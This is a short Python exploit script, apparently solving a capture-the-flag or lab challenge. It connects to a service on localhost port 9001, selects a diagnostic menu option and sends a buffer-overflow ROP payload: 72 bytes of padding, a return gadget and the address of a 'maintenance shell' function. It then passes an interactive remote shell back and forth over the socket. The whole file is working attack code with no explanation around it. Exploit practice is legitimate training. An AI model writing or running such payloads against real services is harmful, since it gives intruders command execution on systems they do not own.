#!/usr/bin/env python3
import socket
import struct

HOST = "127.0.0.1"
PORT = 9001

OFFSET = 72
RET = 0x401016
MAINTENANCE_SHELL = 0x401270


def p64(value):
    return struct.pack("<Q", value)


sock = socket.create_connection((HOST, PORT))

# Banner/menu
data = sock.recv(4096)
print(data.decode(errors="replace"), end="")

# Select diagnostic report
sock.sendall(b"2\n")

# Diagnostic prompt
data = sock.recv(4096)
print(data.decode(errors="replace"), end="")

# ROP payload
payload = b"A" * OFFSET
payload += p64(RET)
payload += p64(MAINTENANCE_SHELL)

sock.sendall(payload)

# Interactive socket shell
while True:
    data = sock.recv(4096)

    if not data:
        break

    print(data.decode(errors="replace"), end="")

    command = input()
    sock.sendall(command.encode() + b"\n")

sock.close()
